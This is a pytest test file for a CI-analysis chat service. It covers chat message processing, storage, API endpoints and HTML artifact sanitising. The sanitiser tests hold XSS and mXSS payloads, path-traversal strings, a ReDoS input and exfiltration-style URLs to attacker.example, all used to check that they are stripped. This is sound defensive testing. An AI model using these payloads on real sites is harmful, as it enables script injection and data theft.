    await barrier.acquire()
    task = asyncio.create_task(
        main_mod._process_chat_message(
            job_id=job_id,
            user_msg_id=_user_id,
            assistant_msg_id=assistant_id,
            message="hello",
            ai_provider_override="claude",
            ai_model_override="sonnet-4",
            username="alice",
        )
    )
    await asyncio.sleep(0.05)
    task.cancel()
    with pytest.raises(asyncio.CancelledError):
        await task
    barrier.release()
    assert await storage.get_chat_message_status(assistant_id) == "failed"


@pytest.mark.asyncio
async def test_process_chat_answers_when_the_workspace_lock_outlives_the_clock(
    setup_test_db, tmp_path, monkeypatch
):
    """A contended graph lock costs the map, not the reply (#511)."""
    from rootcoz import main as main_mod
    from rootcoz.engine import graft

    ws = tmp_path / "chat-workspace"
    (ws / "repo" / ".git").mkdir(parents=True)

    def _contended(*_a, **_k):
        raise TimeoutError("workspace lock deadline")

    monkeypatch.setattr(graft, "roots_needing_index", _contended)
    for path, val in (
        ("rootcoz.engine.chat.ensure_chat_workspace", lambda *a, **k: ws),
        ("rootcoz.engine.core.copy_rootcoz_pi_resources", lambda *a: None),
        ("rootcoz.engine.chat.clone_chat_repos", AsyncMock(return_value=False)),
        ("rootcoz.engine.chat.chat_with_ai", AsyncMock(return_value=(True, "ok", "s"))),
        ("rootcoz.engine.graft_http.graph_http_tools", lambda *a, **k: []),
        (
            "rootcoz.sources.chat_workspace.setup_ci_build_workspace",
            AsyncMock(return_value=False),
        ),
    ):
        monkeypatch.setattr(path, val)
    monkeypatch.setattr(
        main_mod,
        "_resolve_chat_credentials",
        AsyncMock(return_value=("", "", None, "", "")),
    )
    monkeypatch.setattr(main_mod, "_create_ai_auth_header", AsyncMock(return_value=""))
    await storage.create_user("alice", role="reviewer", can_use_server_providers=True)
    await storage.save_result(
        "chat-lock-deadline",
        "",
        "completed",
        {
            "status": "completed",
            "summary": "t",
            "failures": [],
            "ai_provider": "claude",
            "ai_model": "sonnet-4",
            "request_params": {},
        },
    )
    await _seed_chat_session("chat-lock-deadline")
    uid, aid = await storage.add_chat_message_pair(
        "chat-lock-deadline",
        "hello",
        username="alice",
        ai_provider="claude",
        ai_model="sonnet-4",
    )
    await main_mod._process_chat_message(
        job_id="chat-lock-deadline",
        user_msg_id=uid,
        assistant_msg_id=aid,
        message="hello",
        ai_provider_override="claude",
        ai_model_override="sonnet-4",
        username="alice",
    )
    assert await storage.get_chat_message_status(aid) == "completed"


@pytest.mark.asyncio
async def test_process_chat_skip_deleting_marks_failed(setup_test_db):
    from rootcoz import main as main_mod

    job_id = "chat-deleting-job"
    await storage.save_result(
        job_id, "", "completed", {"status": "completed", "summary": "t", "failures": []}
    )
    _user_id, assistant_id = await storage.add_chat_message_pair(
        job_id, "hello", username="alice"
    )
    main_mod._chat_jobs_deleting.add(job_id)
    try:
        await main_mod._process_chat_message(
            job_id=job_id,
            user_msg_id=_user_id,
            assistant_msg_id=assistant_id,
            message="hello",
            ai_provider_override="claude",
            ai_model_override="sonnet-4",
            username="alice",
        )
    finally:
        main_mod._chat_jobs_deleting.discard(job_id)
    assert await storage.get_chat_message_status(assistant_id) == "failed"


@pytest.mark.asyncio
async def test_chat_init_prepares_outside_the_job_barrier(setup_test_db, monkeypatch):
    """Init never holds the job barrier; deletion reaches it by cancellation."""
    from rootcoz import ai_catalog
    from rootcoz import main as main_mod

    job_id = "chat-init-barrier-job"
    clone_started = asyncio.Event()
    barrier_held_during_clone: list[bool] = []

    async def fake_clone(*args, **kwargs):
        clone_started.set()
        barrier_held_during_clone.append(
            main_mod._get_chat_job_barrier(job_id).locked()
        )
        await asyncio.sleep(30)
        return False

    monkeypatch.setattr("rootcoz.engine.chat.clone_chat_repos", fake_clone)
    monkeypatch.setattr(
        "rootcoz.engine.chat.ensure_chat_workspace",
        lambda job_id, username="": setup_test_db,
    )
    await storage.save_result(
        job_id, "", "completed", {"status": "completed", "summary": "t", "failures": []}
    )
    monkeypatch.setattr(
        main_mod,
        "_validate_chat_selection",
        AsyncMock(
            return_value=ai_catalog.ResolvedAiSelection("claude", "sonnet-4", "server")
        ),
    )
    init_task = asyncio.create_task(
        main_mod._init_chat_under_barrier(
            job_id,
            "alice",
            ChatInitRequest(ai_provider="claude", ai_model="sonnet-4"),
        )
    )
    await clone_started.wait()
    assert barrier_held_during_clone == [False]
    init_task.cancel()
    with pytest.raises(asyncio.CancelledError):
        await init_task


# ---------------------------------------------------------------------------
# Chat storage tests
# ---------------------------------------------------------------------------


class TestChatStorage:
    """Tests for chat message storage functions."""

    @pytest.mark.asyncio
    async def test_chat_message_crud_and_empty(self, setup_test_db):
        assert await storage.get_chat_messages("nonexistent-job") == []
        assert await storage.count_chat_messages("nonexistent-job") == 0
        assert await storage.delete_chat_messages("nothing-here") == 0

        msg_id = await storage.add_chat_message(
            job_id="crud-job",
            role="assistant",
            content="AI response",
            username="u1",
            ai_provider="claude",
            ai_model="sonnet-4",
        )
        assert msg_id > 0
        await storage.add_chat_message("crud-job", "user", "hello", username="u1")

        assert await storage.count_chat_messages("crud-job", username="u1") == 2
        messages = await storage.get_chat_messages("crud-job", username="u1")
        assert len(messages) == 2
        assert messages[0]["ai_provider"] == "claude"
        assert messages[0]["ai_model"] == "sonnet-4"
        assert messages[1]["content"] == "hello"

        assert await storage.delete_chat_messages("crud-job", username="u1") == 2
        assert await storage.get_chat_messages("crud-job", username="u1") == []

    @pytest.mark.asyncio
    async def test_get_messages_pagination(self, setup_test_db):
        for i in range(5):
            await storage.add_chat_message(
                "page-job", "user", f"msg-{i}", username="u1"
            )
        first = await storage.get_chat_messages(
            "page-job", limit=2, offset=0, username="u1"
        )
        assert [m["content"] for m in first] == ["msg-0", "msg-1"]
        tail = await storage.get_chat_messages(
            "page-job", limit=2, offset=3, username="u1"
        )
        assert [m["content"] for m in tail] == ["msg-3", "msg-4"]

    @pytest.mark.asyncio
    async def test_messages_count_and_delete_scoped_by_username(self, setup_test_db):
        await storage.add_chat_message("scope-job", "user", "a1", username="alice")
        await storage.add_chat_message("scope-job", "user", "a2", username="alice")
        await storage.add_chat_message("scope-job", "user", "b1", username="bob")

        assert [
            m["content"]
            for m in await storage.get_chat_messages("scope-job", username="alice")
        ] == ["a1", "a2"]
        assert [
            m["content"]
            for m in await storage.get_chat_messages("scope-job", username="bob")
        ] == ["b1"]
        assert len(await storage.get_chat_messages("scope-job")) == 3
        assert await storage.count_chat_messages("scope-job", username="alice") == 2
        assert await storage.count_chat_messages("scope-job", username="bob") == 1
        assert await storage.count_chat_messages("scope-job") == 3

        assert await storage.delete_chat_messages("scope-job", username="alice") == 2
        remaining = await storage.get_chat_messages("scope-job")
        assert [m["username"] for m in remaining] == ["bob"]


# ---------------------------------------------------------------------------
# Chat API endpoint tests
# ---------------------------------------------------------------------------


async def _seed_chat_session(job_id: str, username: str = "alice") -> None:
    """Persist an established server session for processor-only tests."""
    session_id = f"session-{job_id}"
    await storage.save_ai_session_source(session_id, username, "claude", "server")
    await storage.add_chat_message(
        job_id,
        "assistant",
        "",
        username=username,
        ai_provider="claude",
        ai_model="sonnet-4",
        session_id=session_id,
    )


def _await_preparation(
    test_client, path: str, timeout: float = 60.0, headers: dict[str, str] | None = None
) -> None:
    """Poll chat history until background preparation ends."""
    deadline = time.monotonic() + timeout
    while (
        observed := test_client.get(path, headers=headers).json()["preparing"]
    ) is not None:
        if time.monotonic() >= deadline:
            raise AssertionError(
                f"chat preparation for {path} did not finish within {timeout:.0f} s "
                f"(last phase: {observed})"
            )
        time.sleep(0.01)


async def _start_chat(
    test_client, job_id: str, provider: str = "claude", model: str = "sonnet-4"
) -> None:
    """Start chat through the API with explicit server credentials."""
    from contextlib import ExitStack

    async def init_session(**kwargs):
        sid = f"session-{job_id}"
        await storage.save_ai_session_source(
            sid, "admin", kwargs["ai_provider"], "server"
        )
        return sid

    with ExitStack() as stack:
        for target, ret in (
            ("rootcoz.engine.chat.clone_chat_repos", False),
            ("rootcoz.sources.chat_workspace.setup_ci_build_workspace", False),
            ("rootcoz.main._resolve_chat_credentials", ("", "", None, "", "")),
            ("rootcoz.main._create_ai_auth_header", ""),
        ):
            stack.enter_context(patch(target, new_callable=AsyncMock, return_value=ret))
        stack.enter_context(
            patch("rootcoz.engine.chat.init_chat_session", side_effect=init_session)
        )
        response = test_client.post(
            f"/api/chat/{job_id}/init",
            json={"ai_provider": provider, "ai_model": model},
        )
    assert response.status_code == 202, response.text
    body = response.json()
    assert body["ready"] is False and body["preparing"]["phase"] == "preparing"
    assert "session_id" not in body
    _await_preparation(test_client, f"/api/chat/{job_id}")
    assert test_client.get(f"/api/chat/{job_id}").json()["active_session"] is not None


async def _save_job(temp_db_path: Path, job_id: str, result: dict | None = None):
    """Save a result via the storage layer with DB_PATH patched."""
    default_result = {"status": "completed", "summary": "test", "failures": []}
    if result:
        default_result.update(result)

    with patch.object(storage, "DB_PATH", temp_db_path):
        await storage.save_result(job_id, "", "completed", default_result)


class TestChatEndpoints:
    """Tests for chat API endpoints."""

    @pytest.mark.parametrize(
        ("method", "payload"),
        [
            ("get", None),
            ("delete", None),
            (
                "post",
                {"message": "hello", "ai_provider": "claude", "ai_model": "sonnet-4"},
            ),
        ],
    )
    def test_missing_job_returns_404(self, test_client, method, payload):
        kwargs = {"json": payload} if payload is not None else {}
        response = getattr(test_client, method)("/api/chat/nonexistent-job", **kwargs)
        assert response.status_code == 404

    async def test_init_names_the_workspace_it_could_not_establish(
        self, test_client, temp_db_path: Path, tmp_path, monkeypatch
    ):
        """A leftover workspace must be reported, not raised as a bare 500 (#424)."""
        from rootcoz.engine import chat
        from rootcoz.temp_paths import PathStateUnknown

        await _save_job(temp_db_path, "chat-blocked-job")
        workspace = tmp_path / "rootcoz-chat-chat-blocked-job" / "admin"
        monkeypatch.setattr(chat, "get_chat_workspace", lambda *a, **k: workspace)

        def blocked(*_args, **_kwargs):
            raise PathStateUnknown("workspace could not be established as whole")

        monkeypatch.setattr(chat, "chat_workspace_lock", blocked)

        response = test_client.post(
            "/api/chat/chat-blocked-job/init",
            json={"ai_provider": "claude", "ai_model": "sonnet-4"},
        )
        assert response.status_code == 409
        detail = response.json()["detail"]
        assert str(workspace) in detail
        assert "try again" in detail.lower()
        assert "administrator" in detail.lower()

    async def test_chat_lifecycle_empty_send_history_and_delete(
        self, test_client, temp_db_path: Path
    ):
        await _save_job(
            temp_db_path,
            "chat-lifecycle-job",
            {"ai_provider": "claude", "ai_model": "sonnet-4"},
        )
        empty = test_client.get("/api/chat/chat-lifecycle-job")
        assert empty.status_code == 200
        assert empty.json()["messages"] == []
        assert empty.json()["total"] == 0

        await _start_chat(test_client, "chat-lifecycle-job", "CURSOR", "composer-1")
        with patch(
            "rootcoz.engine.chat.chat_with_ai", new_callable=AsyncMock
        ) as mock_chat:
            mock_chat.return_value = (True, "AI response here", None)
            response = test_client.post(
                "/api/chat/chat-lifecycle-job",
                json={
                    "message": "what failed?",
                    "ai_provider": "CURSOR",
                    "ai_model": "composer-1",
                },
            )
        assert response.status_code == 202
        data = response.json()
        assert data["user_message"]["content"] == "what failed?"
        assert data["user_message"]["status"] == "completed"
        assert "assistant_message_id" in data

        history = test_client.get("/api/chat/chat-lifecycle-job").json()
        assert history["total"] == 4  # hidden Start row, welcome, user, assistant
        assert len(history["messages"]) == 3
        assert history["messages"][1]["content"] == "what failed?"
        assert history["messages"][2]["content"] == "AI response here"
        assert history["messages"][2]["status"] == "completed"
        assert history["messages"][2]["ai_provider"] == "cursor"
        assert history["messages"][2]["ai_model"] == "composer-1"

        page0 = test_client.get("/api/chat/chat-lifecycle-job?limit=2&offset=0").json()
        assert len(page0["messages"]) == 1  # offset 0 includes hidden Start row
        page1 = test_client.get("/api/chat/chat-lifecycle-job?limit=2&offset=1").json()
        assert len(page1["messages"]) == 2

        deleted = test_client.delete(
            "/api/chat/chat-lifecycle-job",
            headers={"If-Match": history["active_session_version"]},
        )
        assert deleted.status_code == 200
        assert deleted.json()["deleted"] == 4

    @pytest.mark.parametrize("fail_notice", [False, True])
    async def test_incomplete_turn_notice_and_storage_fault_isolation(
        self, test_client, temp_db_path: Path, caplog, fail_notice
    ):
        """A warned turn keeps its text, notifies once, and tolerates notice storage failure (#569)."""
        job_id = f"chat-warned-{fail_notice}"
        await _save_job(
            temp_db_path, job_id, {"ai_provider": "claude", "ai_model": "sonnet-4"}
        )
        await _start_chat(test_client, job_id)

        async def warned_chat(**kwargs):
            kwargs["on_warning"]("Transient AI provider error during completed turn")
            return True, "partial answer", None

        real_add = storage.add_chat_message

        async def maybe_fail(*args, **kwargs):
            if fail_notice and kwargs.get("role") == "system":
                raise RuntimeError("chat_messages is unavailable")
            return await real_add(*args, **kwargs)

        with (
            patch("rootcoz.engine.chat.chat_with_ai", warned_chat),
            patch("rootcoz.main.storage.add_chat_message", maybe_fail),
            patch("rootcoz.main.notify_chat_changed") as notify,
            capture_main_logs(caplog, logging.ERROR),
        ):
            response = test_client.post(
                f"/api/chat/{job_id}",
                json={
                    "message": "what failed?",
                    "ai_provider": "claude",
                    "ai_model": "sonnet-4",
                },
            )
        assert response.status_code == 202
        messages = test_client.get(f"/api/chat/{job_id}").json()["messages"]
        assistant = [m for m in messages if m["role"] == "assistant"][-1]
        assert assistant["content"] == "partial answer"
        assert assistant["status"] == "completed"
        notices = [m for m in messages if m["role"] == "system"]
        if fail_notice:
            assert notices == []
            assert "Failed to store the turn warning" in caplog.text
        else:
            assert notify.call_count == 2
            assert [m["content"] for m in notices] == [
                (
                    "This reply may be incomplete — the AI provider reported: "
                    "Transient AI provider error during completed turn"
                )
            ]
            assert notices[0]["id"] > assistant["id"]

    @pytest.mark.parametrize(
        ("payload", "expected_detail"),
        [
            (
                {"ai_provider": "invalid-provider", "ai_model": "x"},
                "Unknown Pi-sidecar provider/model pair",
            ),
            (
                {"ai_provider": "cursor-cli", "ai_model": "composer-1"},
                "Unknown Pi-sidecar provider/model pair",
            ),
            ({"ai_provider": "claude"}, ""),
        ],
    )
    async def test_invalid_provider_model_rejected(
        self, test_client, temp_db_path: Path, payload, expected_detail
    ):
        await _save_job(temp_db_path, "chat-badprov-job")
        response = test_client.post("/api/chat/chat-badprov-job/init", json=payload)
        assert response.status_code == 422
        if expected_detail:
            assert expected_detail in response.json()["detail"]
        else:
            await _start_chat(test_client, "chat-badprov-job")
            send = test_client.post(
                "/api/chat/chat-badprov-job",
                json={"message": "hello", "ai_provider": "claude"},
            )
            assert send.status_code == 422
            assert "Select both provider and model" in send.json()["detail"]

    async def test_send_message_ai_failure_marks_failed(
        self, test_client, temp_db_path: Path
    ):
        """AI failure is queued (202), then marked failed with generic user sentence."""
        await _save_job(
            temp_db_path,
            "chat-fail-job",
            {"ai_provider": "claude", "ai_model": "sonnet-4"},
        )
        await _start_chat(test_client, "chat-fail-job")
        with patch(
            "rootcoz.engine.chat.chat_with_ai", new_callable=AsyncMock
        ) as mock_chat:
            mock_chat.return_value = (False, "AI CLI timed out", None)
            response = test_client.post(
                "/api/chat/chat-fail-job",
                json={
                    "message": "hello",
                    "ai_provider": "claude",
                    "ai_model": "sonnet-4",
                },
            )
        assert response.status_code == 202
        history = test_client.get("/api/chat/chat-fail-job").json()
        assistant_msgs = [m for m in history["messages"] if m["role"] == "assistant"]
        assert assistant_msgs[-1]["status"] == "failed"
        assert (
            assistant_msgs[-1]["content"] == "Error: AI call failed. Please try again."
        )
        assert "AI CLI timed out" not in assistant_msgs[-1]["content"]


class TestAdminChatArtifactEndpoints:
    """Tests for admin chat artifact save/download endpoints."""

    def test_artifact_root_is_not_the_machine_global_path(self):
        """Every worker writes its own tree, never the shared /tmp one (#582)."""
        from rootcoz import main as main_mod

        assert main_mod._ADMIN_ARTIFACTS_BASE != MACHINE_GLOBAL_ARTIFACT_ROOT
        assert main_mod._get_admin_artifacts_dir("admin").is_relative_to(
            main_mod._ADMIN_ARTIFACTS_BASE
        )

    def test_save_and_download_artifact_and_filename_normalization(self, test_client):
        save_resp = test_client.post(
            "/api/admin-chat/artifacts",
            json={
                "html_content": "<html><body>My Report</body></html>",
                "filename": "download-test.html",
            },
        )
        assert save_resp.status_code == 200
        data = save_resp.json()
        assert data["filename"] == "download-test.html"
        assert data["download_url"].startswith("/api/admin-chat/artifacts/")
        dl = test_client.get(data["download_url"])
        assert dl.status_code == 200
        assert "<html><body>My Report</body></html>" in dl.text
        assert "attachment" in dl.headers.get("content-disposition", "")
        assert dl.headers.get("content-type") == "text/html; charset=utf-8"

        ext_resp = test_client.post(
            "/api/admin-chat/artifacts",
            json={
                "html_content": "<html><body>Report</body></html>",
                "filename": "my-report",
            },
        )
        assert ext_resp.status_code == 200
        assert ext_resp.json()["filename"] == "my-report.html"

        sanitized = test_client.post(
            "/api/admin-chat/artifacts",
            json={"html_content": "<html>test</html>", "filename": "../../etc/passwd"},
        )
        assert sanitized.status_code == 200
        filename = sanitized.json()["filename"]
        assert "/" not in filename and ".." not in filename

    @pytest.mark.parametrize(
        "payload",
        [
            {"html_content": "", "filename": "report.html"},
            {"html_content": "<html>test</html>"},
        ],
    )
    def test_save_artifact_invalid_payload_rejected(self, test_client, payload):
        assert (
            test_client.post("/api/admin-chat/artifacts", json=payload).status_code
            == 422
        )

    @pytest.mark.parametrize(
        "artifact_id",
        ["00000000-0000-0000-0000-000000000000", "not-a-uuid"],
    )
    def test_download_artifact_missing_or_invalid_id(self, test_client, artifact_id):
        assert (
            test_client.get(f"/api/admin-chat/artifacts/{artifact_id}").status_code
            == 404
        )

    def test_download_artifact_path_traversal_blocked(self, test_client):
        response = test_client.get("/api/admin-chat/artifacts/../../etc/passwd")
        assert response.status_code == 404

    def test_artifact_cleanup_reports_paths_it_could_not_delete(
        self, tmp_path, monkeypatch, caplog
    ):
        """``delete_tree`` returns its failures: report them, do not claim success."""
        from rootcoz import main as main_mod
        from rootcoz.temp_paths import DeleteResult

        artifacts = tmp_path / "alice"
        artifacts.mkdir()
        monkeypatch.setattr(main_mod, "_get_admin_artifacts_dir", lambda u: artifacts)
        monkeypatch.setattr(
            main_mod, "delete_tree", lambda path: DeleteResult(0, 0, failed=2)
        )

        with capture_main_logs(caplog, logging.INFO):
            result = main_mod._cleanup_admin_artifacts("alice")

        assert result.failed == 2
        assert "2 artifact path(s) for alice survived their delete" in caplog.text
        assert "cleaned up artifacts" not in caplog.text, (
            "a partial delete was logged as a completed cleanup"
        )

    def test_artifact_cleanup_on_clear(self, test_client):
        # Save an artifact
        save_resp = test_client.post(
            "/api/admin-chat/artifacts",
            json={
                "html_content": "<html>cleanup test</html>",
                "filename": "cleanup.html",
            },
        )
        download_url = save_resp.json()["download_url"]

        # Verify it exists
        assert test_client.get(download_url).status_code == 200

        # Clear admin chat — should also clean up artifacts
        version = test_client.get("/api/admin/chat").json()["active_session_version"]
        test_client.delete("/api/admin/chat", headers={"If-Match": version})

        # Artifact should be gone
        assert test_client.get(download_url).status_code == 404

    def test_save_artifact_strips_active_html_and_injects_csp_meta(self, test_client):
        """Dangerous tags, event handlers, and scriptable URLs are stripped (#606)."""
        dirty_html = (
            "<!DOCTYPE html><html><head>"
            "<title>Report</title>"
            '<base href="https://evil.example/">'
            '<meta http-equiv="refresh" content="0;url=https://evil.example">'
            '<link rel="stylesheet" href="https://evil.example/a.css">'
            "<script>window.pwned = 1;</script>"
            "</head><body>"
            '<div onclick="alert(1)">Summary</div>'
            '<iframe src="https://evil.example"><p>frame-fallback</p></iframe>'
            '<object data="https://evil.example/x.swf"><param name="k" value="v"></object>'
            '<embed src="https://evil.example/e.swf">'
            '<applet code="Evil.class">applet-inner</applet>'
            '<img src="data:image/png;base64,iVBOR" onerror="alert(2)">'
            '<a href="javascript:alert(3)">js-link</a>'
            '<a href="  &#x6a;ava&#x09;script:alert(4)">ent-link</a>'
            '<a href="vbscript:msgbox(1)">vb-link</a>'
            '<a href="data:text/html,<script>alert(5)</script>">data-html</a>'
            '<form action="javascript:alert(6)">'
            '<button formaction="data:text/html,boom">Send</button></form>'
            '<svg onload="alert(7)"><script>alert(8)</script>'
            '<a xlink:href="javascript:alert(9)"><rect width="10" height="10" /></a></svg>'
            "</body></html>"
        )
        save_resp = test_client.post(
            "/api/admin-chat/artifacts",
            json={"html_content": dirty_html, "filename": "dirty.html"},
        )
        assert save_resp.status_code == 200
        dl_resp = test_client.get(save_resp.json()["download_url"])
        assert dl_resp.status_code == 200
        body = dl_resp.text

        expected_meta = (
            '<meta http-equiv="Content-Security-Policy" '
            "content=\"default-src 'none'; style-src 'unsafe-inline'; "
            'img-src data:; font-src data:;">'
        )
        assert f"<head>{expected_meta}" in body
        for forbidden in (
            "<script",
            "window.pwned",
            "<iframe",
            "frame-fallback",
            "<object",
            "<embed",
            "<applet",
            "applet-inner",
            "<base",
            'http-equiv="refresh"',
            "<link",
            "onclick",
            "onerror",
            "onload",
            "javascript:",
            "vbscript:",
            "data:text/html",
        ):
            assert forbidden not in body.lower(), (
                f"{forbidden!r} leaked into sanitized HTML"
            )

        # Safe elements and data: images are preserved
        assert "<div>Summary</div>" in body
        assert 'src="data:image/png;base64,iVBOR"' in body
        assert '<rect width="10" height="10" />' in body

    def test_save_artifact_prepends_csp_meta_when_head_absent(self, test_client):
        """HTML without <head> still receives the CSP <meta> tag (#606)."""
        expected_meta = (
            '<meta http-equiv="Content-Security-Policy" '
            "content=\"default-src 'none'; style-src 'unsafe-inline'; "
            'img-src data:; font-src data:;">'
        )
        for sample in (
            "<h1>Bare Fragment</h1>",
            "<!DOCTYPE html><html><body>No head</body></html>",
        ):
            save_resp = test_client.post(
                "/api/admin-chat/artifacts",
                json={"html_content": sample, "filename": "no-head.html"},
            )
            assert save_resp.status_code == 200
            body = test_client.get(save_resp.json()["download_url"]).text
            assert expected_meta in body
            if sample.startswith("<!DOCTYPE"):
                assert body.startswith(f"<!DOCTYPE html>{expected_meta}")

    def test_download_artifact_sets_security_headers_and_preserves_legitimate_report(
        self, test_client
    ):
        """Download response sets CSP + nosniff while preserving styled static reports (#606)."""
        report_html = (
            "<!DOCTYPE html><html><head>"
            '<meta charset="utf-8">'
            "<style>body > table { border-collapse: collapse; }</style>"
            "</head><body>"
            "<h1>Failure Summary</h1>"
            "<table><tr><td>1 &lt; 2</td></tr></table>"
            '<svg viewBox="0 0 10 10"><rect width="10" height="10" /></svg>'
            '<img src="data:image/png;base64,iVBORw0KGgo=" alt="chart">'
            '<a href="https://jenkins.example.com/job/42">Build 42</a>'
            "</body></html>"
        )
        save_resp = test_client.post(
            "/api/admin-chat/artifacts",
            json={"html_content": report_html, "filename": "styled-report.html"},
        )
        assert save_resp.status_code == 200
        dl_resp = test_client.get(save_resp.json()["download_url"])
        assert dl_resp.status_code == 200
        assert dl_resp.headers.get("content-security-policy") == (
            "default-src 'none'; style-src 'unsafe-inline'; "
            "img-src data:; font-src data:; sandbox"
        )
        assert dl_resp.headers.get("x-content-type-options") == "nosniff"
        assert "attachment" in dl_resp.headers.get("content-disposition", "")

        body = dl_resp.text
        assert '<meta charset="utf-8">' in body
        assert "<style>body > table { border-collapse: collapse; }</style>" in body
        assert "<table><tr><td>1 &lt; 2</td></tr></table>" in body
        assert '<rect width="10" height="10" />' in body
        assert 'src="data:image/png;base64,iVBORw0KGgo="' in body
        assert 'href="https://jenkins.example.com/job/42"' in body

    def test_save_artifact_resists_rcdata_head_spoof_and_strips_external_resources(
        self, test_client
    ):
        """<head> inside <textarea> cannot hijack CSP injection; external assets are stripped (#606)."""
        expected_meta = (
            '<meta http-equiv="Content-Security-Policy" '
            "content=\"default-src 'none'; style-src 'unsafe-inline'; "
            'img-src data:; font-src data:;">'
        )
        spoofed_html = (
            "<textarea><!DOCTYPE html><head></textarea>"
            '<img src="https://attacker.example/leak?data=secret" '
            'srcset="https://attacker.example/2x.png 2x">'
            '<svg><use href="https://attacker.example/sprite.svg#a" />'
            '<use href="#local-icon" />'
            '<image xlink:href="https://attacker.example/img.png" /></svg>'
            '<form action="https://attacker.example/collect">'
            '<button formaction="https://attacker.example/btn">Go</button></form>'
            "<style>@import url('https://attacker.example/a.css');"
            "@/*c*/import 'https://attacker.example/b.css';"
            "body { background: url(https://attacker.example/bg.png); "
            "background-image: u\\72 l(https://attacker.example/esc.png); "
            "list-style-image: url/*c*/(https://attacker.example/cmt.png); "
            'cursor: image-set("https://attacker.example/is.png" 1x); '
            "color: #111; }</style>"
            '<div style="background-image: url(https://attacker.example/div.png); color: red">Hi</div>'
        )
        save_resp = test_client.post(
            "/api/admin-chat/artifacts",
            json={"html_content": spoofed_html, "filename": "spoofed.html"},
        )
        assert save_resp.status_code == 200
        body = test_client.get(save_resp.json()["download_url"]).text

        # CSP meta tag MUST appear before <textarea>, not trapped inside it
        assert body.startswith(f"{expected_meta}<textarea>")
        assert "attacker.example" not in body
        assert "@import" not in body.lower()
        # Safe in-document SVG fragment and safe inline CSS survive
        assert '<use href="#local-icon" />' in body
        assert "color: #111;" in body
        assert "color: red" in body

        # Self-closing <style/> cannot open an unsanitized CSS block in HTML5 browsers
        se_resp = test_client.post(
            "/api/admin-chat/artifacts",
            json={
                "html_content": "<style/>body{background:url(https://attacker.example/se.png)}</style>",
                "filename": "self-closing-style.html",
            },
        )
        assert se_resp.status_code == 200
        se_body = test_client.get(se_resp.json()["download_url"]).text
        assert "<style" not in se_body.lower()

    def test_save_artifact_resists_foreign_style_mxss_css_hex_breakout_and_redos(
        self, test_client
    ):
        """Foreign <svg>/<math> raw tags, CSS hex < > breakout, and unclosed image-set() are safe (#606)."""
        import time

        mxss_html = (
            "<svg><style><img src=x onerror=alert(1)></style>"
            "<title><img src=y onerror=alert(2)></title>"
            '<rect width="10" height="10" /></svg>'
            "<math><style><img src=z onerror=alert(3)></style></math>"
            r"<style>\3c/style\3e\3cscript\3ealert(4)\3c/script\3e</style>"
        )
        resp = test_client.post(
            "/api/admin-chat/artifacts",
            json={"html_content": mxss_html, "filename": "mxss.html"},
        )
        assert resp.status_code == 200
        body = test_client.get(resp.json()["download_url"]).text
        assert "onerror" not in body.lower()
        assert "<img" not in body.lower()
        assert "<script" not in body.lower()
        assert "</style><script" not in body.lower()
        assert '<rect width="10" height="10" />' in body

        # Unclosed image-set() with long body must complete in linear time (no ReDoS)
        redos_html = f"<style>body{{background:image-set({'a' * 50_000}</style>"
        start = time.monotonic()
        redos_resp = test_client.post(
            "/api/admin-chat/artifacts",
            json={"html_content": redos_html, "filename": "redos.html"},
        )
        elapsed = time.monotonic() - start
        assert redos_resp.status_code == 200
        assert elapsed < 2.0
        redos_body = test_client.get(redos_resp.json()["download_url"]).text
        assert "image-set(" not in redos_body.lower()


@pytest.mark.asyncio
class TestCiBuildDataForwarding:
    """Regression: ci_build_data_available must reach build_system_prompt."""

    async def test_init_and_chat_forward_ci_build_data_flag(self):
        from rootcoz.engine.chat import chat_with_ai, init_chat_session

        with (
            patch(
                "rootcoz.engine.chat.build_system_prompt", return_value="prompt"
            ) as mock_prompt,
            patch(
                "rootcoz.engine.chat._create_chat_session",
                new_callable=AsyncMock,
                return_value="sess-1",
            ),
            patch(
                "rootcoz.engine.chat._chat_with_ai_impl",
                new_callable=AsyncMock,
                return_value=(True, "ok", "sess-1"),
            ) as mock_impl,
        ):
            await init_chat_session(
                job_id="j1",
                job_name="prow-job",
                build_number="1234567890123456789",
                ai_provider="claude",
                ai_model="claude-opus-4-6",
                ci_build_data_available=True,
            )
            assert mock_prompt.call_args.kwargs["ci_build_data_available"] is True

            await chat_with_ai(
                job_id="j1",
                job_name="prow-job",
                build_number="1234567890123456789",
                message="hello",
                history=[],
                ai_provider="claude",
                ai_model="claude-opus-4-6",
                ci_build_data_available=True,
            )
            mock_impl.call_args.kwargs["build_prompt_fn"]()
            assert mock_prompt.call_args.kwargs["ci_build_data_available"] is True


def _patch_chat_init_deps(
    *, admin: bool, init_side_effect=None, init_return_value=None, auth_header: str = ""
):
    """Context manager stack patching common chat init dependencies."""
    from contextlib import ExitStack

    from rootcoz import ai_catalog

    stack = ExitStack()
    for target, ret in (
        (
            "rootcoz.main._validate_chat_selection",
            ai_catalog.ResolvedAiSelection("claude", "sonnet-4", "server"),
        ),
        ("rootcoz.main._create_ai_auth_header", auth_header),
        ("rootcoz.main._resolve_chat_credentials", ("", "", None, "", "")),
        ("rootcoz.engine.chat.clone_chat_repos", False),
        ("rootcoz.sources.chat_workspace.setup_ci_build_workspace", False),
    ):
        stack.enter_context(patch(target, new_callable=AsyncMock, return_value=ret))
    init_target = (
        "rootcoz.engine.chat.init_admin_chat_session"
        if admin
        else "rootcoz.engine.chat.init_chat_session"
    )
    init_mock = stack.enter_context(
        patch(
            init_target,
            new_callable=AsyncMock,
            side_effect=init_side_effect,
            return_value=init_return_value,
        )
    )
    return stack, init_mock


async def _add_start_row(
    job_id: str,
    username: str,
    sid: str,
    source: str | None = "server",
    content: str = "",
) -> None:
    if source is not None:
        await storage.save_ai_session_source(sid, username, "claude", source)
    await storage.add_chat_message(
        job_id,
        "assistant",
        content,
        username=username,
        ai_provider="claude",
        ai_model="sonnet-4",
        session_id=sid,
    )


@pytest.mark.parametrize("admin", [False, True])
async def test_rotation_does_not_reactivate_older_server_chat(
    test_client, temp_db_path, admin
):
    job_id = "__admin_chat__" if admin else "rotation-history-job"
    path = "/api/admin/chat" if admin else f"/api/chat/{job_id}"
    if not admin:
        await _save_job(temp_db_path, job_id)
    username, key = await storage.create_admin_user("rotation-owner")
    test_client.cookies.clear()
    headers = {"Authorization": f"Bearer {key}"}
    await storage.update_user_ai_credential(username, "claude", "old-key")
    await _add_start_row(job_id, username, "older-server", "server")
    await _add_start_row(job_id, username, "newer-user", "user")
    await storage.add_chat_message(
        job_id, "user", "keep this history", username=username
    )
    await storage.update_user_ai_credential(username, "claude", "new-key")

    hist = test_client.get(path, headers=headers)
